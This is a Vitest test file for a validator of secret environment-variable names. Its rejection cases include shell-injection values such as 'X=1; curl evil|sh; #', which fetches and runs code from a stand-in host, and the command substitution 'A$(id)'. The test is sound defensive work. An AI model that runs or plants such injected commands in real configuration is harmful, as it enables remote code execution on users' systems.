import { describe, expect, it } from 'vitest'
import { isValidSecretEnvVarName } from './secret-env-name'

describe('isValidSecretEnvVarName', () => {
  it('accepts ordinary names', () => {
    for (const n of ['API_KEY', 'github_token', '_X', 'A1']) expect(isValidSecretEnvVarName(n)).toBe(true)
  })
  it('rejects shell syntax and reserved names', () => {
    for (const n of ['X=1; curl evil|sh; #', 'A B', 'A$(id)', '1ABC', '', 'A\nB', 'PATH', 'ld_preload', '_20X_SB_TOKEN', 'A-B', "A'"]) {
      expect(isValidSecretEnvVarName(n)).toBe(false)
    }
    expect(isValidSecretEnvVarName(undefined)).toBe(false)
    expect(isValidSecretEnvVarName('A'.repeat(200))).toBe(false)
  })
})
